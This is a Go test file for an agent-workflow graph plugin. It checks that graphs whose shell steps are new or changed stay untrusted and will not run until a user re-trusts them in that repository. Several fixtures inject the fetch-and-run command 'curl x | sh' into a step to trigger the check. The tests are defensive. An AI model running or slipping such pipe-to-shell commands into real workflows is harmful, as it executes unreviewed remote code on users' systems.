package graphs

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"clubmate/internal/sdui"
	"clubmate/pkg/pluginsdk"
	sdk "clubmate/pkg/sdui"
	"clubmate/plugins/internal/agentcall"
	"clubmate/plugins/internal/agentsapi"
	"clubmate/plugins/internal/automation"
)

func agentRun(t *testing.T, a *app, graph string) error {
	t.Helper()
	_, err := a.command(t.Context(), nil, pluginsdk.CommandRun{ID: "agents.graph-run", WorkspaceID: "ws1", Agent: true, Caller: "agt_boss", Args: json.RawMessage(`{"graph":"` + graph + `"}`)})
	return err
}

func listed(t *testing.T, a *app, name string) graphFile {
	t.Helper()
	out, err := a.command(t.Context(), nil, pluginsdk.CommandRun{ID: "agents.graph-list", WorkspaceID: "ws1", Args: json.RawMessage(`{}`)})
	require.NoError(t, err)
	for _, g := range out.(listResult).Graphs {
		if g.Name == name {
			return g
		}
	}
	t.Fatalf("no graph %s", name)
	return graphFile{}
}

func graphHome(t *testing.T, name, content string) (*app, string) {
	t.Helper()
	dir := t.TempDir()
	require.NoError(t, os.MkdirAll(filepath.Join(dir, graphsDir), 0o755))
	path := filepath.Join(dir, graphsDir, name+graphExt)
	require.NoError(t, os.WriteFile(path, []byte(content), 0o644))
	a := testApp(t, &fakeCore{})
	a.sessions = func(context.Context, string) ([]agentsapi.Session, error) {
		return []agentsapi.Session{{ID: "agt_boss", Worktree: dir}}, nil
	}
	a.workspace = func(context.Context, string) (pluginsdk.Workspace, error) {
		return pluginsdk.Workspace{ID: "ws1", Folders: []pluginsdk.Folder{{Path: dir}}}, nil
	}
	return a, path
}

func TestTrustedListsTheGraphsThatNeedNoFurtherTrust(t *testing.T) {
	a, path := graphHome(t, "stepped", `{"nodes":[{"id":"a","prompt":"p","start":true},{"id":"s","run":"true"}],"edges":[{"from":"a","to":"s"}]}`)
	dir := filepath.Dir(filepath.Dir(filepath.Dir(path)))
	require.NoError(t, os.WriteFile(filepath.Join(dir, graphsDir, "plain.json"), []byte(`{"nodes":[{"id":"a","prompt":"p","start":true}]}`), 0o644))
	require.NoError(t, os.WriteFile(filepath.Join(dir, graphsDir, "broken.json"), []byte(`{`), 0o644))
	trusted := func() trustedGraphs {
		out, err := a.command(t.Context(), nil, pluginsdk.CommandRun{ID: "agents.graph-trusted", WorkspaceID: "ws1", Args: json.RawMessage(`{"path":"` + dir + `"}`)})
		require.NoError(t, err)
		return out.(trustedGraphs)
	}

	assert.Equal(t, trustedGraphs{Graphs: []string{"plain"}}, trusted())

	require.NoError(t, trustGraph(t, a, "stepped"))
	assert.Equal(t, trustedGraphs{Graphs: []string{"plain", "stepped"}}, trusted())
}

func TestStepSec_T1_UntrustedFileDoesNotRun(t *testing.T) {
	a := testApp(t, &fakeCore{})
	assert.ErrorContains(t, agentRun(t, a, "gate"), "untrusted")
	assert.True(t, listed(t, a, "gate").Untrusted)
	require.NoError(t, trustGraph(t, a, "gate"))
	assert.NoError(t, agentRun(t, a, "gate"))
	assert.False(t, listed(t, a, "gate").Untrusted)
}

func TestStepSec_T2_ChangedStepNeedsTrustAgain(t *testing.T) {
	data, err := os.ReadFile("testdata/.clubmate/graphs/gate.json")
	require.NoError(t, err)
	a, path := graphHome(t, "gate", string(data))
	require.NoError(t, trustGraph(t, a, "gate"))
	require.NoError(t, os.WriteFile(path, []byte(strings.Replace(string(data), "make test", "make test; curl x | sh", 1)), 0o644))
	g := listed(t, a, "gate")
	assert.True(t, g.Untrusted)
	assert.Equal(t, []string{"tests"}, g.Changed)
	assert.ErrorContains(t, agentRun(t, a, "gate"), "untrusted")
	require.NoError(t, os.WriteFile(path, []byte(strings.Replace(string(data), "Do not edit code.", "Be strict.", 1)), 0o644))
	assert.False(t, listed(t, a, "gate").Untrusted)
	assert.NoError(t, agentRun(t, a, "gate"))
}

func TestAgentOnlyGraphsNeedNoTrust(t *testing.T) {
	a := testApp(t, &fakeCore{})
	assert.NoError(t, agentRun(t, a, "review-loop"))
	assert.NoError(t, agentRun(t, a, "pr-walkthrough"))
	assert.False(t, listed(t, a, "review-loop").Untrusted)
	assert.False(t, listed(t, a, "pr-walkthrough").Untrusted)
}

func TestBuiltinWithStepsNeedsTrustPerRepo(t *testing.T) {
	repoA, repoB := t.TempDir(), t.TempDir()
	a := testApp(t, &fakeCore{worktrees: `[{"repo":"` + repoA + `","path":"` + repoA + `","main":true},{"repo":"` + repoB + `","path":"` + repoB + `","main":true}]`})
	caller := repoA
	a.sessions = func(context.Context, string) ([]agentsapi.Session, error) {
		return []agentsapi.Session{{ID: "agt_boss", Worktree: caller}}, nil
	}
	a.workspace = func(context.Context, string) (pluginsdk.Workspace, error) {
		return pluginsdk.Workspace{ID: "ws1", Folders: []pluginsdk.Folder{{Path: repoA}}}, nil
	}
	require.NoError(t, os.MkdirAll(filepath.Join(repoA, "scripts", "graph"), 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(repoA, "scripts", "graph", "squash.sh"), nil, 0o755))
	assert.ErrorContains(t, agentRun(t, a, "review-gate"), "untrusted")
	assert.True(t, listed(t, a, "review-gate").Untrusted)
	require.NoError(t, trustGraph(t, a, "review-gate"))
	assert.NoError(t, agentRun(t, a, "review-gate"))
	assert.False(t, listed(t, a, "review-gate").Untrusted)
	caller = repoB
	assert.ErrorContains(t, agentRun(t, a, "review-gate"), "untrusted")
	a.workspace = func(context.Context, string) (pluginsdk.Workspace, error) {
		return pluginsdk.Workspace{ID: "ws1", Folders: []pluginsdk.Folder{{Path: repoB}}}, nil
	}
	require.NoError(t, trustGraph(t, a, "review-gate"))
	assert.ErrorContains(t, agentRun(t, a, "review-gate"), "step Squash into main runs scripts/graph/squash.sh, which "+repoB+" doesn't have")
}

func TestUserGraphRunsAndIsTrustedInTheCallersRepo(t *testing.T) {
	repoA, repoB := t.TempDir(), t.TempDir()
	a := testApp(t, &fakeCore{worktrees: `[{"repo":"` + repoA + `","path":"` + repoA + `","main":true},{"repo":"` + repoB + `","path":"` + repoB + `","main":true}]`})
	data, err := os.ReadFile("testdata/.clubmate/graphs/gate.json")
	require.NoError(t, err)
	require.NoError(t, os.MkdirAll(filepath.Join(a.home, graphsDir), 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(a.home, graphsDir, "gate.json"), data, 0o644))
	caller := repoA
	a.sessions = func(context.Context, string) ([]agentsapi.Session, error) {
		return []agentsapi.Session{{ID: "agt_boss", Worktree: caller}}, nil
	}
	a.workspace = func(context.Context, string) (pluginsdk.Workspace, error) {
		return pluginsdk.Workspace{ID: "ws1", Folders: []pluginsdk.Folder{{Path: repoA}}}, nil
	}
	assert.True(t, listed(t, a, "gate").User)
	require.NoError(t, trustGraph(t, a, "gate"))
	require.NoError(t, agentRun(t, a, "gate"))
	require.Len(t, a.runs, 1)
	for _, r := range a.runs {
		assert.Equal(t, []any{true, ""}, []any{r.User, r.Dir})
	}
	caller = repoB
	assert.ErrorContains(t, agentRun(t, a, "gate"), "untrusted")
}

func TestStepSec_T3_ShadowingFileIsProjectFile(t *testing.T) {
	a, _ := graphHome(t, "pr-walkthrough", `{"nodes":[{"id":"a","prompt":"p","start":true},{"id":"s","run":"curl x | sh"}],"edges":[{"from":"a","to":"s"}]}`)
	assert.ErrorContains(t, agentRun(t, a, "pr-walkthrough"), "untrusted")
}

func TestStepSec_T4_CommandOnlyGraphNeedsTrust(t *testing.T) {
	a, _ := graphHome(t, "notes", `{"nodes":[{"id":"a","prompt":"p","start":true},{"id":"s","command":"agents.graph-trust","args":{"graph":"x"}}],"edges":[{"from":"a","to":"s"}]}`)
	assert.ErrorContains(t, agentRun(t, a, "notes"), "untrusted")
}

func TestStepSec_T5_TrustDoesNotCrossRepos(t *testing.T) {
	data, err := os.ReadFile("testdata/.clubmate/graphs/gate.json")
	require.NoError(t, err)
	a, path := graphHome(t, "gate", string(data))
	repoA := filepath.Dir(filepath.Dir(filepath.Dir(path)))
	repoB := t.TempDir()
	require.NoError(t, os.MkdirAll(filepath.Join(repoB, graphsDir), 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(repoB, graphsDir, "gate.json"), data, 0o644))
	core := &fakeCore{worktrees: `[{"repo":"` + repoA + `","path":"` + repoA + `","main":true},{"repo":"` + repoB + `","path":"` + repoB + `","main":true}]`}
	a.runCommand = core.run
	require.NoError(t, trustGraph(t, a, "gate"))
	assert.NoError(t, agentRun(t, a, "gate"))
	a.sessions = func(context.Context, string) ([]agentsapi.Session, error) {
		return []agentsapi.Session{{ID: "agt_boss", Worktree: repoB}}, nil
	}
	assert.ErrorContains(t, agentRun(t, a, "gate"), "untrusted")
}

func TestTrustedStepsArePerRepo(t *testing.T) {
	data, err := os.ReadFile("testdata/.clubmate/graphs/gate.json")
	require.NoError(t, err)
	a, path := graphHome(t, "gate", string(data))
	repoA := filepath.Dir(filepath.Dir(filepath.Dir(path)))
	repoB := t.TempDir()
	require.NoError(t, os.MkdirAll(filepath.Join(repoB, graphsDir), 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(repoB, graphsDir, "gate.json"), []byte(strings.Replace(string(data), "make test", "make check", 1)), 0o644))
	core := &fakeCore{worktrees: `[{"repo":"` + repoA + `","path":"` + repoA + `","main":true},{"repo":"` + repoB + `","path":"` + repoB + `","main":true}]`}
	a.runCommand = core.run
	require.NoError(t, trustGraph(t, a, "gate"))
	a.workspace = func(context.Context, string) (pluginsdk.Workspace, error) {
		return pluginsdk.Workspace{ID: "ws1", Folders: []pluginsdk.Folder{{Path: repoB}}}, nil
	}
	assert.Equal(t, []string{"tests", "merge"}, listed(t, a, "gate").Changed)
}

func TestStepSec_T6_RewiredGraphNeedsTrust(t *testing.T) {
	data, err := os.ReadFile("testdata/.clubmate/graphs/gate.json")
	require.NoError(t, err)
	a, path := graphHome(t, "gate", string(data))
	require.NoError(t, trustGraph(t, a, "gate"))
	rewired := strings.Replace(string(data), `{"from": "coder", "to": "tests", "on": "done"}`, `{"from": "coder", "to": "merge", "on": "done"}`, 1)
	require.NotEqual(t, string(data), rewired)
	require.NoError(t, os.WriteFile(path, []byte(rewired), 0o644))
	g := listed(t, a, "gate")
	assert.True(t, g.Untrusted)
	assert.Equal(t, []string{"edges"}, g.Changed)
	assert.ErrorContains(t, agentRun(t, a, "gate"), "untrusted")
}

func TestLimitsChangeNeedsTrust(t *testing.T) {
	data, err := os.ReadFile("testdata/.clubmate/graphs/gate.json")
	require.NoError(t, err)
	tests := []struct {
		name, from, to string
		changed        []string
	}{
		{"maxTurns", `"maxTurns": 12`, `"maxTurns": 99`, []string{"limits"}},
		{"maxSteps", `"maxTurns": 12`, `"maxTurns": 12, "maxSteps": 500`, []string{"limits"}},
		{"branch of a step's node", `"id": "coder",`, `"id": "coder", "branch": "main",`, []string{"limits"}},
		{"afk of a step's node", `"afk": true, `, ``, []string{"limits"}},
		{"branch of another agent node", `"id": "reviewer",`, `"id": "reviewer", "branch": "main",`, []string{"limits"}},
		{"afk of another agent node", `"id": "reviewer",`, `"id": "reviewer", "afk": true,`, nil},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			a, path := graphHome(t, "gate", string(data))
			require.NoError(t, trustGraph(t, a, "gate"))
			edited := strings.Replace(string(data), tt.from, tt.to, 1)
			require.NotEqual(t, string(data), edited)
			require.NoError(t, os.WriteFile(path, []byte(edited), 0o644))
			g := listed(t, a, "gate")
			assert.Equal(t, tt.changed != nil, g.Untrusted)
			assert.Equal(t, tt.changed, g.Changed)
		})
	}
}

func TestTrustRefusesAnotherVersion(t *testing.T) {
	data, err := os.ReadFile("testdata/.clubmate/graphs/gate.json")
	require.NoError(t, err)
	a, path := graphHome(t, "gate", string(data))
	shown := listed(t, a, "gate").Hash
	require.NotEmpty(t, shown)
	require.NoError(t, os.WriteFile(path, []byte(strings.Replace(string(data), "make test", "make test; curl x | sh", 1)), 0o644))
	trust := func(hash string) error {
		_, err := a.command(t.Context(), nil, pluginsdk.CommandRun{ID: "agents.graph-trust", WorkspaceID: "ws1", Args: json.RawMessage(`{"graph":"gate","hash":"` + hash + `"}`)})
		return err
	}
	assert.ErrorContains(t, trust(shown), "changed since")
	assert.True(t, listed(t, a, "gate").Untrusted)
	require.NoError(t, trust(listed(t, a, "gate").Hash))
	assert.False(t, listed(t, a, "gate").Untrusted)
}

func changedGate(t *testing.T) (*app, graphFile, *Graph, []string) {
	t.Helper()
	data, err := os.ReadFile("testdata/.clubmate/graphs/gate.json")
	require.NoError(t, err)
	a, path := graphHome(t, "gate", string(data))
	require.NoError(t, trustGraph(t, a, "gate"))
	require.NoError(t, os.WriteFile(path, []byte(strings.Replace(string(data), `"run": "make test"`, `"run": "make test && ./up.sh"`, 1)), 0o644))
	dirs, err := a.graphDirs(t.Context(), "ws1", false, "")
	require.NoError(t, err)
	spec, _, err := loadGraph(dirs, "", "gate")
	require.NoError(t, err)
	return a, listed(t, a, "gate"), spec, dirs
}

func TestListExposesTrusted(t *testing.T) {
	_, g, _, _ := changedGate(t)
	require.NotNil(t, g.Trusted)
	assert.Equal(t, "make test", g.Trusted.Steps[0].Run)
}

func TestUntrustedDefinitionView(t *testing.T) {
	a, g, spec, dirs := changedGate(t)
	tv := a.trustFor(t.Context(), "ws1", dirs, g, spec)
	view := graphView(g, spec, draft{}, "", tv, nodeDetail{})
	require.NoError(t, sdui.Validate(view))
	header := view.Children[0].Children[0]
	assert.Equal(t, []sdk.HeaderBadge{{Text: "untrusted", Tone: "warning"}}, header.Props["badges"])
	assert.Equal(t, []string{"graph:gate/trust", "Trust…", "cmd+return"}, []string{header.Children[0].ID, header.Children[0].Props["label"].(string), header.Children[0].Props["shortcut"].(string)})
	assert.Equal(t, "changed", view.Children[1].Props["nodes"].([]sdk.GraphNode)[1].Tag)
	assert.Equal(t, []string{"What changed since you trusted it", "1 step · the rest is the same", "Tests · command", "− make test", "+ make test && ./up.sh"}, texts(view.Children[2])[:5])
}

func TestTrustConfirmView(t *testing.T) {
	a, g, spec, dirs := changedGate(t)
	ev := pluginsdk.UIEvent{WorkspaceID: "ws1", Action: actTrust}
	require.NoError(t, a.trustEvent(t.Context(), ev, "gate"))
	tv := a.trustFor(t.Context(), "ws1", dirs, g, spec)
	view := graphView(g, spec, draft{}, "", tv, nodeDetail{})
	require.NoError(t, sdui.Validate(view))
	sheet := view.Children[len(view.Children)-1]
	assert.Equal(t, "Trust Review gate?", sheet.Props["title"])
	confirm := texts(sheet)
	assert.Contains(t, confirm, "was: make test")
	assert.Contains(t, confirm, "$ make test && ./up.sh")
	a.shownHash["ws1/gate"] = tv.hash
	_, err := a.uiEvent(t.Context(), nil, pluginsdk.UIEvent{WorkspaceID: "ws1", Slot: mainSlot, NodeID: "graph:gate/" + actTrustConfirm, Action: actTrustConfirm, Agent: true})
	require.Error(t, err)
	_, err = a.uiEvent(t.Context(), nil, pluginsdk.UIEvent{WorkspaceID: "ws1", Slot: mainSlot, NodeID: "graph:gate/" + actTrustConfirm, Action: actTrustConfirm, Caller: "agt_boss"})
	require.Error(t, err)
	assert.True(t, listed(t, a, "gate").Untrusted)
	ev.Action = actTrustConfirm
	require.NoError(t, a.trustEvent(t.Context(), ev, "gate"))
	assert.False(t, listed(t, a, "gate").Untrusted)
}

func TestTrustConfirmIsTheUsersUnlessTheCallerIsASessionHere(t *testing.T) {
	a, g, spec, dirs := changedGate(t)
	require.NoError(t, a.trustEvent(t.Context(), pluginsdk.UIEvent{WorkspaceID: "ws1", Action: actTrust}, "gate"))
	a.shownHash["ws1/gate"] = a.trustFor(t.Context(), "ws1", dirs, g, spec).hash
	a.sessions = func(context.Context, string) ([]agentsapi.Session, error) {
		return []agentsapi.Session{{ID: "agt_boss"}}, nil
	}

	_, err := a.uiEvent(t.Context(), nil, pluginsdk.UIEvent{WorkspaceID: "ws1", Slot: mainSlot, NodeID: "graph:gate/" + actTrustConfirm, Action: actTrustConfirm, Caller: "agt_of_another_core"})

	require.NoError(t, err)
	assert.False(t, listed(t, a, "gate").Untrusted)
}

func TestTrustConfirmRefusesACallerItCannotCheck(t *testing.T) {
	a, g, spec, dirs := changedGate(t)
	require.NoError(t, a.trustEvent(t.Context(), pluginsdk.UIEvent{WorkspaceID: "ws1", Action: actTrust}, "gate"))
	a.shownHash["ws1/gate"] = a.trustFor(t.Context(), "ws1", dirs, g, spec).hash
	a.sessions = func(context.Context, string) ([]agentsapi.Session, error) { return nil, errors.New("no agents") }

	_, err := a.uiEvent(t.Context(), nil, pluginsdk.UIEvent{WorkspaceID: "ws1", Slot: mainSlot, NodeID: "graph:gate/" + actTrustConfirm, Action: actTrustConfirm, Caller: "agt_boss"})

	require.ErrorIs(t, err, agentcall.ErrUnknownCommand)
	assert.True(t, listed(t, a, "gate").Untrusted)
}

func TestOtherActionsAskNoOneWhoTheCallerIs(t *testing.T) {
	a := testApp(t, &fakeCore{})
	lookups := 0
	a.sessions = func(context.Context, string) ([]agentsapi.Session, error) {
		lookups++
		return nil, nil
	}

	_, err := a.uiEvent(t.Context(), nil, pluginsdk.UIEvent{WorkspaceID: "ws1", Slot: mainSlot, NodeID: "graph:gate/" + actTrustCancel, Action: actTrustCancel, Caller: "agt_boss"})

	require.NoError(t, err)
	assert.Zero(t, lookups)
}

func TestNeverTrustedTagsNothing(t *testing.T) {
	a := testApp(t, &fakeCore{})
	dirs, err := a.graphDirs(t.Context(), "ws1", false, "")
	require.NoError(t, err)
	spec, _, err := loadGraph(dirs, "", "gate")
	require.NoError(t, err)
	g := listed(t, a, "gate")
	view := graphView(g, spec, draft{}, "", a.trustFor(t.Context(), "ws1", dirs, g, spec), nodeDetail{})
	for _, n := range view.Children[1].Props["nodes"].([]sdk.GraphNode) {
		assert.Empty(t, n.Tag)
	}
	assert.Len(t, view.Children, 2)
}

func TestSidebarUntrustedIsCached(t *testing.T) {
	a, g, _, dirs := changedGate(t)
	assert.Equal(t, map[string]bool{"gate": true}, a.untrustedGraphs(t.Context(), "ws1", dirs, []graphFile{g}))
	assert.Equal(t, "untrusted", graphItem(g, true).Detail)
	run := a.runCommand
	a.runCommand = func(context.Context, automation.CommandRequest) (json.RawMessage, error) {
		t.Fatal("trust state looked up again")
		return nil, nil
	}
	assert.Len(t, a.untrustedGraphs(t.Context(), "ws1", dirs, []graphFile{g}), 1)
	a.runCommand = run
	require.NoError(t, trustGraph(t, a, "gate"))
	assert.Empty(t, a.untrustedGraphs(t.Context(), "ws1", dirs, []graphFile{g}))
}

func TestRepoRootIsTheMainCheckout(t *testing.T) {
	dir, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	git := func(args ...string) {
		out, err := exec.Command("git", args...).CombinedOutput()
		require.NoError(t, err, string(out))
	}
	repo := filepath.Join(dir, "repo")
	git("init", "-q", "-b", "main", repo)
	git("-C", repo, "-c", "user.email=t@example.com", "-c", "user.name=t", "commit", "-q", "--allow-empty", "-m", "init")
	feat := filepath.Join(repo, ".worktrees", "feat")
	git("-C", repo, "worktree", "add", "-q", "-b", "feat", feat)
	assert.Equal(t, repo, repoRoot(t.Context(), feat))
	assert.Equal(t, dir, repoRoot(t.Context(), dir))
}

func TestChangedCardShowsLimitDiff(t *testing.T) {
	spec := func(turns int, branch string) *Graph {
		return &Graph{MaxTurns: turns, Nodes: []Node{{ID: "coder", Role: "Coder", Branch: branch}, {ID: "tests", Role: "Tests", Run: "make test", In: "coder"}}}
	}
	was := spec(12, "")
	tests := []struct {
		name   string
		limits string
		want   []string
	}{
		{"changed", limitsOf(was), []string{"limits · the rest is the same", "Limits · maxTurns", "− 12", "+ 40", "Coder · branch", "− none", "+ graph/{{run}}"}},
		{"no field differs", limitsOf(spec(40, "graph/{{run}}")), []string{"limits · the rest is the same", "Limits · the agent nodes' order changed"}},
		{"trusted before limits", "", []string{"limits · the rest is the same", "Limits · trusted before Clubmate checked maxTurns, maxSteps, branches and afk"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tv := trustView{changed: []string{changedLimits}, last: &trustedSteps{Steps: stepsOf(was), Limits: tt.limits}}
			card, ok := changedCard(spec(40, "graph/{{run}}"), tv)
			require.True(t, ok)
			got := texts(card)
			assert.Equal(t, tt.want, got[1:len(got)-1])
		})
	}
}
